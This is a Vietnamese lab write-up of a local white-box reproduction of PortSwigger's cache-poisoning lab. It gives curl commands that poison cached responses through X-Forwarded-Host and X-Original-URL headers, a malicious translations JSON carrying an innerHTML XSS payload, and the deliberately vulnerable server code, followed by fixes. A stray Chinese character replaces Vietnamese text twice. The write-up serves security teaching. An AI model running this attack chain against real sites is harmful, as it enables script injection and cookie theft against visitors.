# Lab: Combining web cache poisoning vulnerabilities (Bản tiếng Việt)

> **PortSwigger Web Security Academy — EXPERT** · tái hiện white-box (Python/aiohttp + Docker)
>
> **Định dạng lab ID gốc:** `https://YOUR-LAB-ID.web-security-academy.net/`
> **Mục tiêu:** đầu độc bộ nhớ đệm (cache) bằng một phản hồi thực thi `alert(document.cookie)` trong trình duyệt của nạn nhân. Một người dùng truy cập trang chủ khoảng một lần mỗi phút và ngôn ngữ của họ được đặt là tiếng Anh (English).
>
> **Nguồn:** [PortSwigger Web Security Academy — Combining web cache poisoning vulnerabilities](https://portswigger.net/web-security/web-cache-poisoning/exploiting/combining-web-cache-poisoning-vulnerabilities)

Một bản tái hiện white-box (hộp trắng): thay vì probing mù (black-box), bạn đọc chính xác mã nguồn khiến cache vừa lưu được vừa phục vụ được phản hồi do kẻ tấn công kiểm soát, truy vết luồng yêu cầu xuyên qua tầng cache trong tiến trình (in-process cache), và tái tạo nguyên văn lời giải chính thức trên các container của bạn.

---

## 1. TL;DR — chạy lab

```bash
docker compose up --build
```

Lab dùng DNS wildcard công khai **`lvh.me`** (→ `127.0.0.1`), nên không cần sửa file `hosts`:

| Dịch vụ | URL | Chạy gì |
|---|---|---|
| `lab` | http://academy.lvh.me:6800 | Máy chủ **có lỗ hổng** (`server.py`) — tấn công cái này |
| `lab-secure` | http://academy.lvh.me:6801 | Máy chủ **đã vá** (`secure_server.py`) — để so sánh |
| `exploit-server` | http://localhost:6802/resources/json/translations.json | Hạ tầng của kẻ tấn công — phục vụ JSON translations độc hại |

Không có Docker? `pip install -r requirements.txt`, rồi chạy `py server.py` (Python ≥ 3.11).

```bash
# Xóa cache của app (làm lại lab sạch sẽ)
curl -s 'http://127.0.0.1:6800/reset' -H 'Host: academy.lvh.me:6800' >/dev/null

# Chạy verify tự động (không cần trình duyệt — kiểm tra chính xác các byte
# mà trình duyệt nạn nhân sẽ nhận và thực thi):
py tests/verify_combining_poisoning.py
# -> 17 passed, 0 failed / RESULT: SOLVED
```

---

## 2. Thử thách

Trang chủ blog nạp một file JSON translations và render chữ giao diện từ nó:

```html
<script src="/resources/json/translations.json"></script>
<script>initTranslations(translations);</script>
```

Ứng dụng nằm sau một **cache** lưu các phản hồi GET với khóa (key) **chỉ dựa trên URL của yêu cầu** (path + query). Header không nằm trong key. Phía sau cache, ứng dụng tôn trọng hai header do kẻ tấn công kiểm soát:

```
X-Forwarded-Host: <host của attacker>  → server fetch JSON translations từ host ĐÓ
X-Original-URL:   /setlang\es          → ghi đè path của request; path chứa dấu gạch chéo ngược
                                          được server chuẩn hóa thành một redirect 302 *cacheable* → /setlang/es
```

`initTranslations()` render giá trị translation bằng `innerHTML` cho mọi ngôn ngữ **trừ tiếng Anh** — vì vậy một giá trị như `</a><img src=1 onerror='alert(document.cookie)' />` chính là payload DOM-XSS.

Ngôn ngữ của nạn nhân là tiếng Anh nên không thể khai thác trực tiếp. Bạn phải **kết hợp hai phản hồi bị đầu độc**: ép họ sang trang tiếng Tây Ban Nha (qua 302 backslash có thể cache) *và* làm trang tiếng Tây Ban Nha đó nạp JSON độc hại của bạn (qua X-Forwarded-Host).

Bắt đầu từ đây:

```
http://academy.lvh.me:6800/
```

---

## 3. Lời giải từng bước (bám sát lời giải chính thức, trên host cục bộ)

### Bước 1 — xác định các header được hỗ trợ

Dùng Burp (hoặc `curl`) để probe trang chủ. Cả `X-Forwarded-Host` và `X-Original-URL` đều làm thay đổi phản hồi → được hỗ trợ (trong lab thật, Param Miner tìm ra chúng).

### Bước 2 — X-Forwarded-Host import JSON tùy ý

App dựng URL translations thành `http://<X-Forwarded-Host>/resources/json/translations.json`:

```bash
curl -s 'http://127.0.0.1:6800/?localized=1' \
  -H 'Host: academy.lvh.me:6800' \
  -H 'X-Forwarded-Host: localhost:6802' | grep -o "onerror='alert(document.cookie)'"
# -> onerror='alert(document.cookie)'   (payload phản chiếu từ exploit server)
```

### Bước 3 — dàn trang JSON độc hại trên exploit server

Trên exploit server, phục vụ `/resources/json/translations.json` kèm `Access-Control-Allow-Origin: *` và một bản dịch `es` độc hại:

```json
{
    "en": { "name": "English" },
    "es": {
        "name": "español",
        "translations": {
            "Return to list": "Volver a la lista",
            "View details": "</a><img src=1 onerror='alert(document.cookie)' />",
            "Description:": "Descripción"
        }
    }
}
```

(Trong lab white-box này, `exploit_server.py` đã phục vụ đúng như vậy tại `http://localhost:6802/resources/json/translations.json`.)

### Bước 4 — đầu độc trang tiếng Tây Ban Nha (GET /?localized=1)

```bash
# dùng cache-buster trước để không seed key thật, rồi mới poison:
curl -s -o /dev/null -w '%{http_code}\n' 'http://127.0.0.1:6800/?localized=1&cb=1' -H 'Host: academy.lvh.me:6800'
curl -s -o /dev/null -w '%{http_code}\n' 'http://127.0.0.1:6800/?localized=1' \
  -H 'Host: academy.lvh.me:6800' -H 'X-Forwarded-Host: localhost:6802'
# giờ một request SẠCH (không header) vẫn nhận body bị đầu độc:
curl -s -D- 'http://127.0.0.1:6800/?localized=1' -H 'Host: academy.lvh.me:6800' | grep -E 'X-Cache|onerror'
# -> X-Cache: hit  +  onerror='alert(document.cookie)'
```

### Bước 5 — tìm redirect ép đổi ngôn ngữ mà có thể cache

Đổi ngôn ngữ bình thường sẽ vào `/setlang/es`, rồi set cookie `lang=es` → phản hồi đó có `Set-Cookie` → **không cache được**. Nhưng trang chủ thỉnh thoảng dùng dấu gạch chéo ngược làm dấu phân cách, và server chuẩn hóa bằng một redirect:

```bash
curl -s -D- -o /dev/null 'http://127.0.0.1:6800/' \
  -H 'Host: academy.lvh.me:6800' -H 'X-Original-URL: /setlang\es' | grep -E 'HTTP/|Location:|Set-Cookie:|Cache-Control:'
# -> HTTP/1.1 302  Location: /setlang/es     (KHÔNG có Set-Cookie → cache được!)
```

### Bước 6 — đầu độc trang chủ (GET /)

```bash
curl -s -o /dev/null -w '%{http_code}\n' 'http://127.0.0.1:6800/' \
  -H 'Host: academy.lvh.me:6800' -H 'X-Original-URL: /setlang\es'
# nạn nhân "sạch" (lang=en) giờ bị ép sang tiếng Tây Ban Nha:
curl -s -D- -o /dev/null 'http://127.0.0.1:6800/' -H 'Host: academy.lvh.me:6800' -H 'Cookie: lang=en' \
  | grep -E 'X-Cache|Location:'
# -> X-Cache: hit   Location: /setlang/es
```

### Bước 7 — mô phỏng nạn nhân

1. Nạn nhân (lang=en) vào `/` → cache phục vụ **302 bị đầu độc → /setlang/es**.
2. Trình duyệt đi theo → `/setlang/es` set cookie `lang=es`, redirect về `/?localized=1`.
3. `/?localized=1` được phục vụ từ cache kèm **JSON độc hại bị đầu độc**.
4. `initTranslations()` (lang=es ≠ en) ghi giá trị translation bằng `innerHTML` → `alert(document.cookie)` chạy.

Gửi lại cả hai request đầu độc liên tiếp để giữ cả hai mục cache bị đầu毒 cho tới khi nạn nhân truy cập (script verify làm việc này và in ra `RESULT: SOLVED`).

---

## 4. White-box: code lỗ hổng

Tất cả nằm trong [`lab_common.py`](lab_common.py):

- **Cache key chỉ theo URL** — `cache_key()` trả về `request.path + "?" + query`; các biến thể header không bao giờ nằm trong key:
  ```python
  def cache_key(request):
      qs = request.query_string
      return request.path + (("?" + qs) if qs else "")
  ```
- **Sink X-Forwarded-Host** — `home()` fetch JSON translations từ host của attacker khi có header (chỉ bản vulnerable):
  ```python
  xfh = request.headers.get("X-Forwarded-Host")
  if xfh and not app_secure():
      ok, translations_text = fetch_remote_json(xfh, "/resources/json/translations.json")
  ```
- **X-Original-URL + chuẩn hóa backslash** — path chứa dấu gạch chéo ngược sinh ra một 302 **không Set-Cookie**, nên `cache_store()` lưu nó:
  ```python
  if "\\" in path:
      norm = path.replace("\\", "/")
      resp = web.HTTPFound(norm)          # 302 có thể cache
  ```
- **Sink DOM-XSS** — `initTranslations()` trong `HOME_HTML` dùng `innerHTML` cho các ngôn ngữ không phải tiếng Anh.

---

## 5. Cách khắc phục

Bản đã vá (`secure_server.py` → `build_app(secure=True)`):

1. **Không bao giờ tin `X-Forwarded-Host` / `X-Original-URL` từ peer không tin cậy** — chỉ tôn trọng từ reverse proxy đã cấu hình (trong lab này không có, nên bỏ qua; translations luôn lấy từ file thật và path không bao giờ bị ghi đè).
2. **Vary cache theo các header làm thay đổi response** — `Vary: X-Forwarded-Host, X-Original-URL, Cookie` để biến thể bị đầu độc không bao giờ được phục vụ cho request sạch.
3. **Làm redirect chuẩn hóa không cache được** — 302 backslash được phát kèm `Cache-Control: no-store`.
4. Ngoài production: key của CDN trên toàn bộ tập header ảnh hưởng response, và thêm `Cache-Control: private` cho mọi response phụ thuộc cookie.

---

## 6. Checklist học tập

- [ ] Một cache chỉ key theo URL có thể bị đầu độc qua *bất kỳ* header nào mà backend tôn trọng.
- [ ] `X-Forwarded-Host` / `X-Original-URL` là các header unkeyed-input kinh điển (dùng Param Miner để tìm).
- [ ] Một redirect không kèm `Set-Cookie` là cacheable — 302 chuẩn hóa backslash chính là kênh bí mật ở đây.
- [ ] DOM-XSS qua `innerHTML` trên dữ liệu JSON bị khai thác khi nguồn JSON có thể bị tráo (ở đây: qua X-Forwarded-Host).
- [ ] Kết hợp hai mục cache bị đầu毒 (ép ngôn ngữ + tiêm payload) để đánh trúng nạn nhân mà bạn không kiểm soát được cài đặt của họ.
- [ ] Fix = allowlist trust-proxy cho forwarded headers + `Vary` trên cache + `no-store` cho redirect chuẩn hóa.

---

*Tái hiện white-box cho bộ [PortSwigger Labs write-ups](../../../README.md). Nguồn: PortSwigger Web Security Academy — [Combining web cache poisoning vulnerabilities](https://portswigger.net/web-security/web-cache-poisoning/exploiting/combining-web-cache-poisoning-vulnerabilities).*
